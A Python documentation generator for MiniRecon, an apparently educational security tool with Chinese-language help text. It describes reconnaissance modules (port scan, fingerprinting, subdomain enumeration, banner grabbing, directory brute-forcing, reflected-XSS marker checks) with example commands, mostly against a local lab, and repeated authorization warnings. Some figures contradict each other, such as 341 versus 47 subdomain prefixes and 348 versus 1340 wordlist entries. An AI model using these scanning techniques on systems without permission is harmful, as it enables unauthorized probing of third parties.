#!/usr/bin/env python3
# MiniRecon — 授权安全测试教学工具
# Copyright (C) 2026 Calvin
# SPDX-License-Identifier: GPL-3.0-or-later
#
# 本程序是自由软件：你可以依据 GNU GPL v3（或更新版本）再分发 / 修改；
# 不提供任何担保。详见根目录 LICENSE。

"""MiniRecon 模块手册生成器。

改了 DATA 里的模块定义后运行：
    python3 docs/build-docs.py
会生成 docs/index.html、docs/assets/docs.css、docs/assets/docs.js
以及每个模块一页 docs/<slug>.html（sqlmap 模块复用 docs/sqlmap-tutorial.html）。
"""
from __future__ import annotations

import html
from pathlib import Path

HERE = Path(__file__).resolve().parent
VERSION = "v2.0.0"
GENERATED = "2026-12-09"

GROUPS = ["侦察", "Web 探测", "注入", "工具箱"]

DATA: list[dict] = []

# === DATA ===


def F(label: str, default: str, how: str, cli: str) -> dict:
    return {"label": label, "default": default, "how": how, "cli": cli}


def EX(title: str, web: list, cli: str, expect: str) -> dict:
    return {"title": title, "web": web, "cli": cli, "expect": expect}


def M(**kwargs) -> None:
    DATA.append(kwargs)


# ---------------------------------------------------------------- 侦察

M(
    slug="port", mod="scan", tag="port", name="端口扫描", group="侦察", auth=True,
    card="TCP connect 扫端口；http(s) 目标顺带抓指纹和缺失安全头。",
    cli="python3 minirecon.py scan 127.0.0.1:8765",
    lead="先看一台主机开了哪些 TCP 端口；目标是 http(s) 时会顺带抓 HTTP 指纹和缺失安全头。",
    why=[
        "扫描结果是后面所有动作的地图：先知道 8765、8000、6379 里哪个在听，再决定用指纹、目录爆破还是 Banner。",
        "它只做 TCP connect，快、安静、不发应用层探测包；代价是拿不到「端口后面到底是什么软件」——那是 HTTP 指纹和 Banner 的事。",
    ],
    fields=[
        F("目标", "127.0.0.1:8765", "IP、域名或完整 URL。填 URL 时只取主机名；http(s) 目标会额外抓一次 HTTP 指纹。", "位置参数"),
        F("端口", "留空 = 32 个常见端口", "支持逗号列表和区间，如 <code>80,443,8000-8100</code>。全量扫描请自己写 <code>1-65535</code>。", "--ports"),
        F("单口超时（秒）", "1", "内网 1 秒够；跨公网或高延迟链路填 2–3。", "--timeout"),
    ],
    examples=[
        EX("在本地靶场上扫一遍",
           [("目标", "127.0.0.1:8765"), ("端口", "留空"), ("单口超时", "1")],
           "python3 minirecon.py scan 127.0.0.1:8765",
           "摘要「扫描 32 个端口，M 个开放」；<b>8765/tcp</b> 一张 info 卡。本机若还有别的服务（比如 8000）会一起列出，属正常。"),
        EX("对 HTTP 目标顺便拿指纹",
           [("目标", "http://127.0.0.1:8765/"), ("端口", "留空"), ("单口超时", "1")],
           "python3 minirecon.py scan http://127.0.0.1:8765/ --json",
           "除端口外多一张「缺少安全响应头」low 卡（CSP / X-Frame-Options / X-Content-Type-Options）。"),
        EX("只扫指定端口",
           [("目标", "127.0.0.1"), ("端口", "8000-8100"), ("单口超时", "2")],
           "python3 minirecon.py scan 127.0.0.1 --ports 8000-8100 --timeout 2",
           "只发这一段端口的连接，结果更少、更快；适合已经知道服务大致范围时复查。"),
    ],
    read=[
        ("开放端口 8765/tcp", "info：端口在听，<code>detail</code> 里是内置服务名（如 http-alt）或 unknown。"),
        ("缺少安全响应头", "low：只对 http(s) 目标出现；不是漏洞，是浏览器侧的加固建议。"),
        ("没有开放端口", "常见端口都关着不是失败——换端口表，或先确认目标真的在跑。"),
        ("超时与耗时", "每个端口单独计时，超时只跳过那一个，不中断整体扫描。"),
    ],
    pits=[
        "只做 TCP connect，不是 SYN 半开扫描；会有连接日志，授权范围内再做。",
        "不做服务版本识别，unknown 端口请交给 Banner 抓取。",
        "公网目标需要 <code>--authorized</code>（终端还会要求手输主机名）；内网和本机自动放行。",
        "扫描自己家宽的公网 IP 时，结果可能只是 NAT 环回（hairpin），不能证明外网真能连进来。",
    ],
    related=["ban", "head", "exp"],
)

M(
    slug="head", mod="fingerprint", tag="head", name="HTTP 指纹", group="侦察", auth=True,
    card="状态码、标题、响应头、技术栈线索和安全头缺口。",
    cli="python3 minirecon.py fingerprint http://127.0.0.1:8765/",
    lead="只看一个 URL 的 HTTP 层：状态码、耗时、响应体大小、标题、技术栈线索、响应头、缺哪些安全头。",
    why=[
        "它比端口扫描快：不扫端口，只发一个 GET，适合先确认「这个站活着吗、是什么站、有没有明显配置问题」。",
        "技术栈线索（Server、X-Powered-By、Cookie 名）只是提示，别当结论；但缺失安全头是能直接截图给开发看的证据。",
        "响应头 / 页面里出现可识别的版本号时，会拿离线 CVE 规则做一次粗筛（<code>data/cve-fingerprints.json</code>）：只说明「这个版本落在已知受影响区间」，不做利用验证。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/", "带 scheme 的完整 URL；跟不跟跳转由程序默认行为决定，先看状态码。", "位置参数"),
        F("超时（秒）", "8", "公网站点偶尔慢，8 秒够；内网可以 3。", "--timeout"),
    ],
    examples=[
        EX("先看靶场长什么样",
           [("目标 URL", "http://127.0.0.1:8765/"), ("超时", "8")],
           "python3 minirecon.py fingerprint http://127.0.0.1:8765/",
           "状态 200、约 1 ms、1832 B；标题「MiniRecon 本地靶场」；<code>Server: MiniLab/0.1</code>；缺失头一条 low 卡。"),
        EX("看一个 HTTPS 站点",
           [("目标 URL", "https://example.com/"), ("超时", "8")],
           "python3 minirecon.py fingerprint https://example.com/ --authorized --yes",
           "HTTPS 目标会额外检查 HSTS；证书本身（签发者、有效期）不在这里，交给 SSL 证书模块。"),
    ],
    read=[
        ("请求概况", "状态码、耗时、字节数、最终 URL——先确认「活着且是我要的那个站」。"),
        ("标题 / 技术栈线索", "标题来自 &lt;title&gt;；hints 是 Server、X-Powered-By 等头里的关键词，只能当线索。"),
        ("缺失安全响应头", "low：HSTS 只对 https 检查；CSP/X-Frame-Options/X-Content-Type-Options 对 http/https 都查。"),
        ("没有卡片", "说明响应头齐全、没有明显配置缺口；不代表站点没有别的漏洞。"),
    ],
    pits=[
        "标题和 Server 头可以伪造或去掉，只能当线索，不是结论。",
        "只发一个请求，不跟完整跳转链，也不执行 JS——SPA 渲染后的内容它看不到。",
        "HTTPS 不打证书链，证书问题看 tls 模块。",
    ],
    related=["scan", "tls", "dir"],
)

M(
    slug="res", mod="dns", tag="res", name="DNS 查询", group="侦察", auth=False,
    card="A / AAAA / 反向解析，不需要授权勾选。",
    cli="python3 minirecon.py dns example.com",
    lead="域名解析 A / AAAA 记录，IP 做反向解析（PTR）。不碰目标网站，只问 DNS。",
    why=[
        "先确认「这个名字到底指到哪」再谈端口和 Web；超时/连不上时，先分清是解析没过还是服务没起。",
        "反向解析能看出 IP 的归属线索：机房 IP 常有 PTR，家宽通常没有。",
    ],
    fields=[
        F("域名或 IP", "example.com", "域名查 A/AAAA；IP 查 PTR。也可以直接填 URL，会自动取主机名。", "位置参数"),
    ],
    examples=[
        EX("查一个公网域名",
           [("域名或 IP", "example.com")],
           "python3 minirecon.py dns example.com",
           "两条 A 记录：104.20.23.154、172.66.147.243（CDN 会变，以当天为准）。"),
        EX("查本机回环",
           [("域名或 IP", "127.0.0.1")],
           "python3 minirecon.py dns 127.0.0.1",
           "A 记录 127.0.0.1，并给一条反向解析 <code>127.0.0.1 → localhost</code>。"),
    ],
    read=[
        ("A / AAAA 记录", "info：域名当前解析到的地址；可能有多条，取决于 CDN/负载均衡。"),
        ("反向解析", "info：IP → PTR 名字；没有 PTR 就不显示这条。"),
        ("解析失败", "low：域名不存在、DNS 不通或被本地策略拦了。"),
        ("没有解析结果", "low：域名存在但没有 A/AAAA，比如只有邮件记录。"),
    ],
    pits=[
        "走系统解析器，本地 hosts 和 DNS 缓存会影响结果；换网络复测最准。",
        "不查 MX / TXT / CNAME / NS；子域枚举看 sub 模块。",
        "没有 AAAA 不代表服务端不支持 IPv6，只说明这个名字没配。",
        "公网查询不需要授权勾选——它只问 DNS，不碰目标服务。",
    ],
    related=["sub", "exp", "net"],
)

M(
    slug="net", mod="net", tag="net", name="网络诊断", group="侦察", auth=False,
    card="ping / traceroute / whois，直接调用系统命令。",
    cli="python3 minirecon.py net ping 127.0.0.1",
    lead="调用系统 ping / traceroute / whois，回答「通不通、经过谁、归谁」。",
    why=[
        "端口扫描告诉你端口开着，但连接失败时要用 ping/traceroute 分清：目标没起、链路不通，还是被防火墙拦。",
        "whois 查 IP/域名归属，配合 PTR 能判断一个地址是家宽、机房还是 CDN。",
    ],
    fields=[
        F("动作", "ping", "下拉三选一：ping、traceroute、whois。动作不同，后面的目标含义也不同。", "子命令"),
        F("目标", "127.0.0.1", "IP 或域名；whois 也可以查域名。", "位置参数"),
    ],
    examples=[
        EX("先 ping 一下",
           [("动作", "ping"), ("目标", "127.0.0.1")],
           "python3 minirecon.py net ping 127.0.0.1",
           "4 packets transmitted, 4 received, 0.0% packet loss；round-trip min/avg/max 约 0.067/0.088/0.132 ms。"),
        EX("看路径",
           [("动作", "traceroute"), ("目标", "127.0.0.1")],
           "python3 minirecon.py net traceroute 127.0.0.1",
           "本机只有一跳：<code>1 localhost (127.0.0.1) …</code>；公网目标会列出沿途网关（最多 12 跳）。"),
        EX("查归属",
           [("动作", "whois"), ("目标", "example.com")],
           "python3 minirecon.py net whois example.com",
           "输出 whois 原文行数；系统没装 whois 时会明确报「缺少 whois」。"),
    ],
    read=[
        ("Ping 结果", "只摘丢包率和 rtt 两行；完整原文放在 CLI 的 output 里。"),
        ("traceroute 完成", "只报行数；具体每一跳在 CLI 文本输出里看。"),
        ("whois 完成", "同样只报行数；JSON 里带 output 原文。"),
        ("超时 / 缺少命令", "low：单次命令最多 40 秒；系统没有对应命令会直接说明。"),
    ],
    pits=[
        "依赖系统命令：macOS 自带 ping/traceroute/whois，精简容器里可能没有。",
        "ICMP 被拦不代表 TCP 不通；服务是否可用看端口和 HTTP。",
        "traceroute 内置最多 12 跳，更远的目标会截断。",
        "whois 查询走公网，慢是正常的；不需要授权勾选。",
    ],
    related=["res", "port", "exp"],
)

M(
    slug="sub", mod="subdomain", tag="sub", name="子域名枚举", group="侦察", auth=True,
    card="341 个常见前缀查 DNS，自动排除泛解析。",
    cli="python3 minirecon.py subdomain example.com --authorized --yes",
    lead="用内置 47 个前缀查 DNS，自动排除泛解析；admin / vpn / gitlab / jenkins 这类敏感前缀标低危。",
    why=[
        "后台、测试环境、CI、数据库常挂在子域上；主站没有入口，不代表整个域没有。",
        "它只做 DNS 字典枚举，不扫端口、不发 HTTP，被动又便宜，适合作为侦察第二步。",
    ],
    fields=[
        F("域名", "example.com", "只填根域名，不要带 <code>https://</code>；带端口/路径会自动清洗。", "位置参数"),
        F("单次解析超时（秒）", "2", "内网 DNS 可以 1；公网域名 2 秒够，慢速 DNS 填 3。", "--timeout"),
        F("并发", "16", "16 已经够快；网络差时降到 8，避免误判超时。", "--threads"),
    ],
    examples=[
        EX("枚举一个公网域",
           [("域名", "example.com"), ("超时", "1"), ("并发", "16")],
           "python3 minirecon.py subdomain example.com --authorized --yes",
           "命中 <code>www.example.com → 104.20.23.154</code>（实测当天，CDN 会变）；没命中的前缀不显示。"),
        EX("泛解析域名",
           [("域名", "wildcard.example.com"), ("超时", "2"), ("并发", "8")],
           "python3 minirecon.py subdomain wildcard.example.com --authorized --yes",
           "所有子域都指向同一个 IP 时自动排除，并提示「检测到泛解析，结果已排除」，不会刷一屏假结果。"),
    ],
    read=[
        ("每个命中一条", "info：子域和解析到的 IP。"),
        ("敏感前缀", "low：admin、vpn、sso、jenkins、gitlab、db、redis、internal 等，命中后优先人工看。"),
        ("没有解析出子域名", "info：内置字典没命中；也可能检测到泛解析后全被排除。"),
        ("泛解析提示", "说明这个域所有子域都指向同一地址，枚举结果不可信。"),
    ],
    pits=[
        "内置前缀只有 47 个，不做证书透明度/被动 DNS，命中率有限。",
        "公网域名要 <code>--authorized</code>（控制台勾授权）；内网域名自动放行。",
        "DNS 有解析不等于服务活着，下一步用端口扫描。",
        "泛解析域名靠单点随机子域判断，极端配置仍可能误判。",
    ],
    related=["res", "port"],
)

M(
    slug="ban", mod="banner", tag="ban", name="Banner 抓取", group="侦察", auth=True,
    card="读 SSH/FTP/Redis/HTTP 的欢迎语，确认端口背后是什么。",
    cli="python3 minirecon.py banner 127.0.0.1 --ports 22,80,6379,8765",
    lead="连上端口读服务欢迎语，确认端口背后到底是什么：SSH、FTP、Redis、HTTP 或未知服务。",
    why=[
        "端口扫描只知道 8000 开着，Banner 能告诉你那是不是 HTTP、Redis 有没有回 PONG。",
        "比 HTTP 指纹更底层：不需要目标返回网页，纯 TCP 也能读到 SSH/FTP 的问候语。",
    ],
    fields=[
        F("目标", "127.0.0.1", "IP 或域名；带 URL 会自动取主机名。", "位置参数"),
        F("端口", "22,80,6379,8000,8765", "逗号列表或区间；留空 = 内置常见端口。", "--ports"),
        F("超时（秒）", "3", "公网目标给 5；TLS 端口可能需要更久才回包。", "--timeout"),
    ],
    examples=[
        EX("看靶场的 8765 是什么服务",
           [("目标", "127.0.0.1"), ("端口", "8765"), ("超时", "3")],
           "python3 minirecon.py banner 127.0.0.1 --ports 8765",
           "卡片标题「8765/tcp HTTP 服务」，detail 是 <code>HTTP/1.0 501 Unsupported method ('HEAD')…</code>。501 只是靶场不支持 HEAD，能回 HTTP 头就说明它是 HTTP。"),
        EX("Redis 端口没有回包时",
           [("目标", "127.0.0.1"), ("端口", "6379"), ("超时", "2")],
           "python3 minirecon.py banner 127.0.0.1 --ports 6379",
           "端口没开：没有卡片。端口开着但不主动说话：标「有服务但没主动回包」，可能是 TLS，或需要客户端先发协议数据。"),
    ],
    read=[
        ("banner 卡", "info：端口、识别出的服务类型（HTTP/SSH/FTP/Redis/MySQL…）和前 160 字节欢迎语。"),
        ("有服务但没主动回包", "info：连上了但没读到数据；不代表没服务，可能只接受特定协议。"),
        ("没有抓到 banner", "info：试过的端口都没响应。"),
        ("HTTP 501 / 400", "也是信息：说明端口后面是 HTTP，只是请求方法不被支持。"),
    ],
    pits=[
        "主动读 banner 会被目标日志记录，授权范围外别扫。",
        "HTTP 类端口会发 HEAD；有些服务要你先说协议，读不到别急着下结论。",
        "没抓到 banner ≠ 端口关；端口扫描和 Banner 结论要合起来看。",
        "公网目标要 <code>--authorized</code>（控制台勾授权），内网自动放行。",
    ],
    related=["port", "exp", "head"],
)

M(
    slug="exp", mod="expose", tag="exp", name="暴露面自检", group="侦察", auth=True,
    card="从攻击者视角看自己的入口：PTR、WHOIS、端口、banner、证书。",
    cli="python3 minirecon.py expose self --authorized --yes",
    lead="站在对方视角体检自己的公网入口：PTR、WHOIS 归属、开放端口、banner、Server 头、页面标题、证书。填 self 会先查本机出口公网 IP。",
    why=[
        "你家里/公司的入口在互联网上长什么样，和你以为的经常不一样：光猫管理口、NAS、数据库、远程桌面都可能被顺手暴露。",
        "它只读公开信息（DNS/WHOIS/端口/HTTP 头），不爆破、不登录，适合上线前自检。",
    ],
    fields=[
        F("你的域名或公网 IP", "（必填）", "填 <code>example.com</code> 或公网 IP；填 <code>self</code> 会先查本机出口 IP。", "位置参数"),
        F("只测这些端口", "留空 = 常见端口", "只关心 22、443 时就写 <code>22,443</code>，比全量扫描快很多。", "--ports"),
        F("超时（秒）", "4", "自检可以给 5；公网上被丢包的端口会拖时间。", "--timeout"),
    ],
    examples=[
        EX("先用本机靶场模拟一遍",
           [("你的域名或公网 IP", "127.0.0.1"), ("只测这些端口", "8765"), ("超时", "4")],
           "python3 minirecon.py expose 127.0.0.1 --ports 8765",
           "PTR: localhost；WHOIS: <code>inetnum 127.0.0.0 - 127.255.255.255</code>；开放 8765/tcp；banner 里有 <code>Server: MiniLab/0.1</code>；页面标题「MiniRecon 本地靶场」。"),
        EX("查自己的公网出口",
           [("你的域名或公网 IP", "self"), ("只测这些端口", "留空"), ("超时", "4")],
           "python3 minirecon.py expose self --authorized --yes",
           "先打印本机出口公网 IP（可能受运营商 CGNAT 影响），再列 PTR/WHOIS/端口/banner。实际暴露面可能比这个 IP 更复杂，见下面「坑」。"),
    ],
    read=[
        ("PTR 反查", "info：没有 PTR 很常见（家宽基本没有）；VPS 可以在服务商后台设 rDNS。"),
        ("WHOIS 归属", "info：只保留 netname/orgname/country/descr/inetnum/route 前几条；查不到会写「未取到」。"),
        ("风险端口", "medium/high：FTP、Telnet、RDP、VNC、MySQL、PostgreSQL、Redis、MongoDB、Elasticsearch 对公网开放。"),
        ("banner / Server / 标题", "info：对公网直接暴露的服务指纹和页面标题。"),
        ("证书", "HTTPS 端口会顺带读证书主体、签发者、有效期。"),
    ],
    pits=[
        "CGNAT 下 <code>self</code> 查到的是运营商共享出口 IP，不代表你家光猫；要查光猫就填它的 WAN IP。",
        "WHOIS 依赖系统 whois 命令，查不到会明确写「未取到」，不会编造归属。",
        "只对自己的资产用；别拿它扫别人的 IP。",
        "端口扫描只覆盖常见端口或你指定的端口，不代表「没有其他暴露」。",
    ],
    related=["port", "ban", "tls"],
)

M(
    slug="shod", mod="shodan", tag="shod", name="Shodan 档案", group="侦察", auth=False,
    card="免注册查 Shodan 公开索引：这个 IP 历史上开过哪些端口、挂过什么主机名和指纹。",
    cli="python3 minirecon.py shodan 1.1.1.1",
    lead="查 Shodan 的全网普查档案：这个 IP 过去被扫到开过哪些端口、有哪些 PTR 主机名、服务指纹（CPE）和关联 CVE。不向目标发包，也不用注册或 API key。",
    why=[
        "自己 scan 只能看到「此刻」；Shodan 的档案能告诉你「过去」——端口曾经开过、服务版本曾经是什么、有没有被标过 CVE。",
        "数据源是 Shodan 官方免费接口 InternetDB（<code>internetdb.shodan.io</code>）：无 key、无注册、限速宽松，每周更新一次。",
        "它只读别人扫好的结果，没有任何包发到目标上，所以不需要勾「已获授权」——这也是它和 scan / banner 最大的区别。",
    ],
    note="周更快照：查得到不代表现在还开着，查不到也不代表没暴露。要确认「现在」，用 <code>scan</code> 或 <code>banner</code> 自己扫一次。",
    fields=[
        F("IP 或域名", "1.1.1.1", "公网 IP 最直接；填域名会先在本机解析出 A/AAAA 再查。填 <code>self</code> 先查本机出口 IP。", "位置参数"),
        F("超时（秒）", "8", "只影响访问 internetdb.shodan.io，和目标无关。", "--timeout"),
        F("跳过缓存", "默认用缓存", "结果默认写进 <code>cache/internetdb/</code>，7 天内重复查同一 IP 不再走网络。", "--no-cache"),
    ],
    examples=[
        EX("查一个有档案的 IP",
           [("IP 或域名", "1.1.1.1"), ("超时", "8"), ("跳过缓存", "否")],
           "python3 minirecon.py shodan 1.1.1.1",
           "摘要「10 个端口、3 个主机名、1 个 CPE、0 个关联 CVE」；卡片列出 53/80/443/2082/2086/2087/2095/2096/8443/8880，CPE 为 <code>cpe:/a:cloudflare:cloudflare</code>，标签 <code>pqc</code>。三个主机名是共享 PTR，不代表都在这台机器上。"),
        EX("查一个没被索引的地址",
           [("IP 或域名", "203.0.113.5"), ("超时", "8"), ("跳过缓存", "否")],
           "python3 minirecon.py shodan 203.0.113.5",
           "只出现一张 info 卡「Shodan 没有这个 IP 的记录」，退出码仍是 0。404 是正常结果，不是查询失败。"),
        EX("看自己公网 IP 在别人眼里长什么样",
           [("IP 或域名", "self"), ("超时", "8"), ("跳过缓存", "是")],
           "python3 minirecon.py shodan self",
           "先查本机出口 IP（可能受 CGNAT 影响），再列出它的历史档案；只有内网地址才会多一张「这是内网 / 保留地址」的低置信度提示卡。"),
    ],
    read=[
        ("Shodan 历史档案", "info：端口数 / 主机名数 / CPE 数 / CVE 数的汇总，并写明这次是实时查还是本地缓存、抓取时间。"),
        ("历史开放端口", "info：Shodan 最后一轮扫到过的端口清单，一个端口一条汇总。"),
        ("风险端口", "medium/high：FTP、Telnet、RDP、VNC、MySQL、PostgreSQL、Redis、MongoDB、Elasticsearch 曾对公网开放；卡里附了 banner 复核命令。"),
        ("关联漏洞", "high（置信度低）：Shodan 按服务版本匹配的 CVE，必须自己确认版本，别直接当结论。"),
        ("指纹（CPE）", "info：Shodan 识别出的软件指纹，例如 <code>cpe:/a:apache:http_server</code>。"),
        ("共享主机名（PTR）", "info：反向解析出来的域名。一个 IP 常被大量虚拟主机 / CDN 共用，名字多不代表都是它的服务。"),
        ("没有记录", "info：HTTP 404 的正常解释——查不到 ≠ 没暴露。"),
    ],
    pits=[
        "这是周更快照，不是实时状态；用它判断「现在有没有洞」会翻车。",
        "PTR 主机名、CPE 都是 Shodan 侧的推断，可能过期或误判（虚拟主机 / CDN 共享 IP 时尤其明显）。",
        "内网 / 保留地址偶尔也有数据（多来自蜜罐或误报），别当成你内网的真实状态。",
        "公开索引不等于授权：查到端口后再去访问 / 攻击，仍然是未授权访问。",
        "InternetDB 免费仅限非商业用途；商业使用需要向 Shodan 买 license。",
    ],
    related=["exp", "ban", "port"],
)

M(
    slug="ast", mod="assets", tag="ast", name="资产库", group="侦察", auth=False,
    card="每次扫描自动存快照，再扫就比出「新开 / 关闭 / 变化」；可跨目标搜端口、看趋势。",
    cli="python3 minirecon.py assets diff 127.0.0.1",
    lead="把每次 scan / banner / expose 的观测存成本地快照；同一个目标再扫一次，自动比出新增了哪些端口、关掉了哪些、banner 和 Server 头变没变。数据存在本地 SQLite（cache/assets.db），不联网、不上传。",
    why=[
        "单次扫描只回答「现在有什么」。资产库回答「变了什么」——新开的端口往往才是真正的风险信号。",
        "扫描完自动入库，不需要额外操作；每次扫描留一张快照，每个目标自动只保留最近 200 张，天天扫同一台机器也不会把库撑大。",
        "只用标准库 sqlite3：和项目其他部分一样零依赖，删掉 cache/assets.db 就等于清空。",
    ],
    note="控制台里只有「目标」一个输入框，看的是最近两张快照的差异；列目标、看历史、清理旧快照用命令行 <code>assets list / show / prune</code>。",
    fields=[
        F("目标", "127.0.0.1", "填 scan / banner / expose 跑过的那个目标（IP 或域名），大小写和末尾斜杠都会被规整。", "位置参数"),
    ],
    examples=[
        EX("看最近一次变化",
           [("目标", "127.0.0.1")],
           "python3 minirecon.py assets diff 127.0.0.1",
           "先打印两张快照的编号、时间、来源，再按 <code>+ 新增 / - 消失 / ~ 变化</code> 列出差异；两次完全一致时输出「两次快照完全一致」。"),
        EX("列出所有有快照的目标",
           [("目标", "（命令行）")],
           "python3 minirecon.py assets overview",
           "表格列出目标、快照数、最近一张快照的观测数、最后活动时间。"),
        EX("跨目标搜一个端口 / 服务",
           [("目标", "（命令行）")],
           "python3 minirecon.py assets search 443",
           "把所有存过 443 的目标列出来（目标 / 类型 / 键 / 值），换 <code>search nginx</code> 还能按服务名搜。"),
        EX("看变更趋势",
           [("目标", "（命令行）")],
           "python3 minirecon.py assets trend 127.0.0.1",
           "逐次列出最近 8 张快照的新增 / 消失 / 变化条数，一眼看出哪天开始变的。"),
        EX("清理旧快照",
           [("目标", "（命令行）")],
           "python3 minirecon.py assets prune --keep 20",
           "每个目标只保留最近 20 张快照，其余连同观测一起删除，并报告删了多少张。"),
    ],
    read=[
        ("新增（+）", "medium：上次没有、这次有的端口 / banner / 头。新开的端口最值得看。"),
        ("消失（-）", "info：上次有、这次没有。可能是服务关了、防火墙规则变了，也可能是这次没扫到。"),
        ("变化（~）", "low：同一个 key 的值变了，例如 <code>OpenSSH_8.9 → OpenSSH_9.6</code>、<code>nginx/1.18 → nginx/1.24</code>。"),
        ("快照数不足", "info：第一次扫只有一张快照，再扫一次才有 diff 可看。"),
    ],
    pits=[
        "diff 只反映「扫到的端口集合」：这次少扫了几个端口，也会显示成「消失」，别误判成服务下线。",
        "banner 可能带时间戳 / 随机串（例如 SMTP 欢迎语、某些自定义服务），会造成「每次都变」的假阳性。",
        "资产库是本地旁路，写库失败不会影响扫描结果；但删掉 <code>cache/assets.db</code> 就真的没有历史了。",
        "它不会替你判断风险：新开端口是信息，不是漏洞结论，仍需 banner / expose / 人工确认。",
    ],
    related=["port", "ban", "exp"],
)



# ---------------------------------------------------------------- Web 探测

M(
    slug="dir", mod="dirb", tag="dir", name="目录爆破", group="Web 探测", auth=True,
    card="348 个常见路径找后台、备份、配置和 .git，带软 404 过滤与并发控制。",
    cli="python3 minirecon.py dirb http://127.0.0.1:8765/",
    lead="对目标 URL 跑一遍内置的 348 个常见路径，找「页面上没有链接但确实存在」的入口。",
    why=[
        "页面上看不到，不等于不存在：<code>/admin</code>、<code>/.git/config</code>、<code>/backup.zip</code> 经常被顺手留在服务器上。",
        "它先随机请求两个不存在的路径当基线，再拿每个词的响应与基线对比；状态相同、长度接近（容差 max(40B, 页面的 2%)）的，判成「软 404」跳过，避免整页都算命中。",
    ],
    note="控制台只有「目标 URL / 单请求超时」两个框；命令行可加 <code>--threads 8</code> 降并发、<code>--wordlist foo.txt</code> 换词表。",
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/", "字典词会拼在这个 URL 后面；有子目录就直接写进 URL（如 <code>/app/</code>）。", "位置参数"),
        F("单请求超时（秒）", "6", "每个词一次请求；公网慢，别小于 3。", "--timeout"),
    ],
    examples=[
        EX("扫本地靶场",
           [("目标 URL", "http://127.0.0.1:8765/"), ("单请求超时", "6")],
           "python3 minirecon.py dirb http://127.0.0.1:8765/",
           "默认并发 16，本地靶场几秒扫完 348 个词；<b>/admin</b> 命中：HTTP 200、1116 B、<code>medium</code>。"),
        EX("公网目标降并发",
           [("目标 URL", "https://example.com/"), ("单请求超时", "6")],
           "python3 minirecon.py dirb https://example.com/ --threads 8 --authorized --yes",
           "公网必须 <code>--authorized</code>（控制台勾授权）；扫得慢是正常的，别把并发拉满。"),
    ],
    read=[
        ("200 命中的路径", "medium：页面真实存在；<code>/admin</code>、<code>/backup</code> 这类直接给出入口线索。"),
        ("401 / 403", "info：路径存在但被保护——后面通常有东西。"),
        ("软 404 排除", "info：随机路径也返回 200 时，按「状态相同 + 长度接近」判成假阳性并跳过。"),
        ("没有命中", "info：内置 348 个词没扫到；用 <code>--wordlist</code> 换更大字典，或先手工看页面源码里的链接。"),
    ],
    pits=[
        "内置词表 1340 个（<code>tools/gen-wordlists.py</code> 生成，可审查、可重跑），不递归、不解析页面链接；要全量就看 <code>--wordlist</code> 挂 seclists，或换 ffuf / dirsearch。",
        "软 404 判定是启发式：状态相同且长度接近就当假阳性，动态页面可能误伤。",
        "每次请求都会进目标日志；公网目标需 <code>--authorized</code>（控制台勾授权）。",
    ],
    related=["leak", "scan", "inj"],
)

M(
    slug="tls", mod="ssl", tag="tls", name="SSL 证书", group="Web 探测", auth=False,
    card="证书主体、签发者、有效期和 SHA256 指纹，顺带算剩余天数。",
    cli="python3 minirecon.py ssl example.com",
    lead="连 443（或指定端口）取证书，看主体、签发者、有效期和指纹。",
    why=[
        "证书过期、自签、域名不匹配是线上最常见的「看起来挂了」原因；它比浏览器早一步给出具体日期和签发者。",
        "只读证书，不做握手强度测试；协议版本和弱套件交给「TLS 配置」模块。",
    ],
    fields=[
        F("域名", "example.com", "只填主机名，不要带 <code>https://</code> 或路径。", "位置参数"),
        F("端口", "443", "标准 HTTPS 就 443；非标准端口自己填。", "--port"),
    ],
    examples=[
        EX("看一个公网站点的证书",
           [("域名", "example.com"), ("端口", "443")],
           "python3 minirecon.py ssl example.com",
           "CN=example.com；签发者 Cloudflare TLS Issuing ECC CA 3；有效期 2026-11-24 → 2027-02-22；SHA256 指纹 <code>56:98:69:…:52:20</code>；剩余约 76 天。"),
        EX("非 443 的 HTTPS 端口",
           [("域名", "127.0.0.1"), ("端口", "8765")],
           "python3 minirecon.py ssl 127.0.0.1 --port 8765",
           "读取失败：<code>无法读取证书 … wrong version number</code>——因为 8765 是纯 HTTP，正常现象，不是证书过期。"),
    ],
    read=[
        ("证书信息", "info：主题、签发者、notBefore/notAfter、SHA256 指纹，剩余天数在 detail 里。"),
        ("即将过期", "medium：剩余少于 30 天。"),
        ("已过期", "high：剩余 ≤ 0 天。"),
        ("无法读取证书", "low / 错误：端口没开、不是 TLS、证书链读不到，或网络不通。"),
    ],
    pits=[
        "读到证书不代表浏览器会信任它：链、吊销、CT 都不在检查范围。",
        "默认端口 443；非标准 HTTPS 端口不填就只能连 443。",
        "纯 HTTP 端口连它必然失败，这是预期不是 bug。",
    ],
    related=["tls2", "head", "exp"],
)

M(
    slug="refl", mod="xss", tag="refl", name="XSS 反射", group="Web 探测", auth=True,
    card="塞唯一标记看是否原样反射；只检测，不执行。",
    cli="python3 minirecon.py xss \"http://127.0.0.1:8765/reflect?q=hello\"",
    lead="往 URL 参数和页面表单里塞一个带唯一标记的 <code>&lt;b&gt;</code> 标签，看它会不会原样回到 HTML 里。",
    why=[
        "反射型 XSS 的本质是「用户输入未经编码就被拼进页面」；这是最容易自动化确认的一类。",
        "现在会看反射落在哪：HTML 文本节点标 high（可直接执行）；落在属性值或 <code>&lt;script&gt;</code> 里标 medium（还要闭合引号/标签才能利用）；落在注释里标 low。",
        "它只做反射检测，不弹窗、不执行 JS——不会真的去攻击浏览器。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/reflect?q=hello", "带参数的完整 URL；参数越多越慢。", "位置参数"),
        F("超时（秒）", "8", "内网 3 秒够；公网 8 秒。", "--timeout"),
    ],
    examples=[
        EX("测靶场的反射点",
           [("目标 URL", "http://127.0.0.1:8765/reflect?q=hello"), ("超时", "8")],
           "python3 minirecon.py xss \"http://127.0.0.1:8765/reflect?q=hello\"",
           "high：参数 <code>q</code> 的标记 <code>&lt;b&gt;mkx…&lt;/b&gt;</code> 原样出现在响应里（未转义）。"),
        EX("有输出编码的站",
           [("目标 URL", "https://example.com/?q=hello"), ("超时", "8")],
           "python3 minirecon.py xss \"https://example.com/?q=hello\" --authorized --yes",
           "low：标记被编码（<code>&amp;lt;b&amp;gt;…</code>）或根本没有反射——说明这个点有基本输出编码。"),
    ],
    read=[
        ("原样反射", "high：输入未经 HTML 编码就回到页面。"),
        ("被编码 / 转义", "low：有输出编码。"),
        ("没有反射", "info：参数被忽略，或页面不包含输入。"),
        ("表单字段也命中", "high/low 同上：页面里的表单字段也会被单独测。"),
    ],
